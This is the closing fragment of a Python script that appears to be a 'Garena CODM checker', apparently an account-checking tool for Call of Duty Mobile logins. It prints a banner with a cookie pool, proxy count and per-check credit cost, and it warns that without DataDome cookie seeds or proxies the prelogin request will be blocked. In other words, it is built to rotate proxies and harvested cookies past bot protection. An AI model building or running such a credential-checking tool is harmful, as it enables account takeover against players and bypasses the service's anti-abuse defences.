    print(f'\n  {B}{C}◈ GARENA CODM CHECKER{X}')
    print(f'  {D}user={user}  '
          f'pool={cm.size()}  proxies={pm.size()}  '
          f'cost/check={CREDITS_PER_CHECK}  '
          f'{"★admin" if is_admin(user) else ""}{X}')

    if cm.size() == 0 and not pm.loaded():
        print(f'  {Y}⚠ no datadome seeds and no proxies — prelogin will 403{X}')
        print(f'  {D}seed seeds.txt or fresh_cookie.txt with datadome values{X}')

    try:
        interactive_menu(cm, pm)
    except KeyboardInterrupt:
        print(f'\n  {Y}⚠ stopped{X}\n')


if __name__ == '__main__':
    main()
